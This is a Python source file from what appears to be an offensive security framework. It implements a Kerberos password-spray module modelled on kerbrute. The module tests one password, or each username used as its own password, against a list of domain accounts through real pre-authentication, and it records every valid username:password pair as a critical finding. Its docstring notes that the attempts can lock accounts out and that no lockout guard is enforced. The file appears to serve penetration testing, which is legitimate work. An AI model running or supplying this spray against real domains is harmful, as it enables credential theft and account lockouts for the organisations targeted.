"""kerberos.password-spray — test one password (or --user-as-pass, each
account's own username) against a list of usernames via real Kerberos
pre-authentication (DESIGN.md §5 credential-access). Mirrors kerbrute's
`passwordspray`.

WARNING: every wrong guess is a real failed logon against the KDC and
increments that account's bad-password count like any other failed
authentication — this can lock accounts out. EngagementConfig already
parses a `lockout_guard` block (DESIGN.md's scope config) but nothing in
the engine enforces it yet, so there's no automatic brake here: use
--delay and a reasonably-sized --userfile, and know your target domain's
lockout threshold before running this live.

No separate --password option here: every leaf command already carries
-p/--password (auth_options), so the spray candidate password is just
that same flag (ctx.auth.password) — adding a second, module-only
--password would collide with it (click warns "parameter used more than
once" and the two values fight over the same dest). For --user-as-pass
mode, where no real password is needed, satisfy the engine's "some
credential must be supplied" check with `--no-pass` instead.
"""
from __future__ import annotations

import time

from froot.core.module import Finding, Module, ModuleContext, ModuleResult, Phase
from froot.core.registry import default_registry
from froot.domains.ad.proto.kerberos_client import KerberosRoastError, check_password


class PasswordSprayModule(Module):
    id = "kerberos.password-spray"
    phase = Phase.CREDACCESS
    attack_ids = ("T1110.003",)
    summary = "Spray one password (or --user-as-pass) against a userlist over Kerberos pre-auth"
    mirrors = "kerbrute passwordspray"
    requires = ()
    options = (
        (("--userfile",), {"required": True, "help": "file with one username per line"}),
        (("--user-as-pass",), {"is_flag": True, "default": False,
                                "help": "spray every account with its own username as the password "
                                        "(ignores -p/--password)"}),
        (("--delay",), {"default": 0, "type": int, "help": "milliseconds to wait between attempts (reduces lockout risk)"}),
    )

    def help_text(self) -> str:
        return super().help_text().replace(f"froot {self.phase.value} ", "froot kerberos ", 1)

    def _read_usernames(self, ctx: ModuleContext) -> list[str]:
        with open(ctx.params["userfile"]) as fh:
            return [line.strip() for line in fh if line.strip()]

    def run(self, ctx: ModuleContext) -> ModuleResult:
        target = ctx.require_target()
        password = ctx.auth.password
        user_as_pass = ctx.params["user_as_pass"]
        delay_ms = ctx.params["delay"]

        if not user_as_pass and not password:
            return ModuleResult(findings=[Finding(summary="-p/--password or --user-as-pass is required")])

        try:
            usernames = self._read_usernames(ctx)
        except OSError as exc:
            return ModuleResult(findings=[Finding(summary=f"could not read --userfile: {exc}")])

        findings = []
        valid, locked = [], []
        for username in usernames:
            candidate = username if user_as_pass else password
            try:
                result = check_password(target, ctx.auth.domain, ctx.auth.dc_ip, username, candidate)
            except KerberosRoastError as exc:
                findings.append(Finding(summary=f"{username}: error ({exc})"))
                continue

            if result.valid:
                valid.append(username)
                findings.append(
                    Finding(
                        summary=f"VALID: {username}:{candidate}", severity="critical",
                        data={"username": username, "password": candidate},
                    )
                )
            elif result.locked_out:
                locked.append(username)
                findings.append(Finding(summary=f"{username}: {result.note}", severity="low"))
            # wrong password / no such user: counted below, not reported
            # individually — too noisy for anything but a tiny wordlist.

            if delay_ms:
                time.sleep(delay_ms / 1000)

        findings.append(
            Finding(summary=f"tested {len(usernames)} account(s): {len(valid)} valid, {len(locked)} locked/disabled")
        )
        return ModuleResult(findings=findings)

    def dry_run(self, ctx: ModuleContext) -> ModuleResult:
        try:
            count = len(self._read_usernames(ctx))
        except OSError as exc:
            return ModuleResult(findings=[Finding(summary=f"could not read --userfile: {exc}")])
        mode = "each account's own username" if ctx.params["user_as_pass"] else "the given -p/--password"
        return ModuleResult(
            findings=[
                Finding(summary=f"would spray {count} account(s) with {mode} over Kerberos pre-auth (no write performed)")
            ]
        )


default_registry.register(PasswordSprayModule())
